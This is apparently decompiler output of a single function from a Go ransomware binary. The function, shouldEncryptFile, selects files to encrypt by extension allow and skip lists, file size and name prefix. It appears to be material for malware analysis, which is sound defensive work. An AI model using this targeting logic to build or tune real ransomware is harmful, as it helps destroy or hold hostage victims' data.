
/* WARNING: Unknown calling convention */
/* Name: main.(*EncryptionEngine).shouldEncryptFile
   Start: 004db7c0
   End: 004db9a0 */

void main___EncryptionEngine__shouldEncryptFile
               (main_EncryptionEngine *param_1,int param_2,uint param_3,int param_4,
               undefined8 param_5)

{
  char cVar1;
  char extraout_AL;
  int iVar2;
  undefined8 extraout_RAX;
  char *extraout_RAX_00;
  char *extraout_RAX_01;
  undefined8 extraout_RAX_02;
  char *extraout_RAX_03;
  int iVar3;
  uint uVar4;
  char extraout_BL;
  char extraout_BL_00;
  int extraout_RBX;
  int extraout_RBX_00;
  undefined8 extraout_RBX_01;
  int extraout_RBX_02;
  int unaff_R14;
  int iStack0000000000000010;
  uint uStack0000000000000018;
  int iStack0000000000000020;
  undefined8 uStack0000000000000028;
  undefined8 in_stack_ffffffffffffffc8;
  undefined8 in_stack_ffffffffffffffd0;
  undefined8 in_stack_ffffffffffffffd8;
  undefined1 in_stack_ffffffffffffffe0;
  
  uStack0000000000000018 = param_3;
  iStack0000000000000010 = param_2;
  uStack0000000000000028 = param_5;
  iStack0000000000000020 = param_4;
                    /* /root/victims/ransom/daf/enc.go:522 */
  while (&stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:522 */
    runtime_morestack_noctxt();
  }
                    /* /usr/local/go/src/internal/stringslite/strings.go:21 */
                    /* /root/victims/ransom/daf/enc.go:524 */
  strings_ToLower(iStack0000000000000010,uStack0000000000000018);
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/strings/strings.go#L522}
                        */
                    /* /usr/local/go/src/internal/stringslite/strings.go:21 */
                    /* /root/victims/ransom/daf/enc.go:524 */
  if ((4 < extraout_RBX) &&
     (runtime_memequal(in_stack_ffffffffffffffc8,in_stack_ffffffffffffffd0,in_stack_ffffffffffffffd8
                       ,in_stack_ffffffffffffffe0), extraout_AL != '\0')) {
                    /* /root/victims/ransom/daf/enc.go:525 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:529 */
  iVar2 = (**(code **)(iStack0000000000000020 + 0x38))(uStack0000000000000028);
  uVar4 = uStack0000000000000018;
  if (iVar2 == 0) {
                    /* /root/victims/ransom/daf/enc.go:530 */
    return;
  }
                    /* /usr/local/go/src/internal/filepathlite/path_windows.go:19 */
                    /* /usr/local/go/src/internal/filepathlite/path.go:216 */
  while (((uVar4 = uVar4 - 1, -1 < (int)uVar4 &&
          (cVar1 = *(char *)(iStack0000000000000010 + uVar4), cVar1 != '\\')) && (cVar1 != '/'))) {
                    /* /usr/local/go/src/internal/filepathlite/path.go:217 */
    if (cVar1 == '.') {
                    /* /usr/local/go/src/internal/filepathlite/path.go:218 */
      iVar3 = uStack0000000000000018 - uVar4;
      iVar2 = (-iVar3 >> 0x3f & uVar4) + iStack0000000000000010;
                    /* /root/victims/ransom/daf/enc.go:534 */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/path/filepath/path.go#L139}
                        */
LAB_004db889:
                    /* /root/victims/ransom/daf/enc.go:534 */
      strings_ToLower(iVar2,iVar3);
                    /* /root/victims/ransom/daf/enc.go:537 */
      runtime_mapaccess2_faststr
                (&datatype_Map_map_string_bool,main_extensionsToSkip,extraout_RAX,extraout_RBX_00);
      if ((extraout_BL != '\0') && (*extraout_RAX_00 != '\0')) {
                    /* /root/victims/ransom/daf/enc.go:538 */
        return;
      }
                    /* /root/victims/ransom/daf/enc.go:542 */
      runtime_mapaccess2_faststr
                (&datatype_Map_map_string_bool,main_extensionsToEncrypt,extraout_RAX,extraout_RBX_00
                );
      if ((extraout_BL_00 != '\0') && (*extraout_RAX_01 != '\0')) {
                    /* /root/victims/ransom/daf/enc.go:543 */
        return;
      }
                    /* /root/victims/ransom/daf/enc.go:547 */
      if ((extraout_RBX_00 == 0) &&
         (iVar2 = (**(code **)(iStack0000000000000020 + 0x38))(uStack0000000000000028), 100 < iVar2)
         ) {
                    /* /root/victims/ransom/daf/enc.go:548 */
        return;
      }
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/path/filepath/path.go#L456}
                        */
      internal_filepathlite_Base(iStack0000000000000010,uStack0000000000000018);
                    /* /root/victims/ransom/daf/enc.go:552 */
      strings_ToLower(extraout_RAX_02,extraout_RBX_01);
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/strings/strings.go#L517}
                        */
                    /* /usr/local/go/src/internal/stringslite/strings.go:17 */
                    /* /root/victims/ransom/daf/enc.go:553 */
      if ((extraout_RBX_02 != 0) && (*extraout_RAX_03 == '~')) {
                    /* /root/victims/ransom/daf/enc.go:554 */
        return;
      }
                    /* /root/victims/ransom/daf/enc.go:557 */
      return;
    }
  }
  iVar3 = 0;
  iVar2 = 0;
  goto LAB_004db889;
}

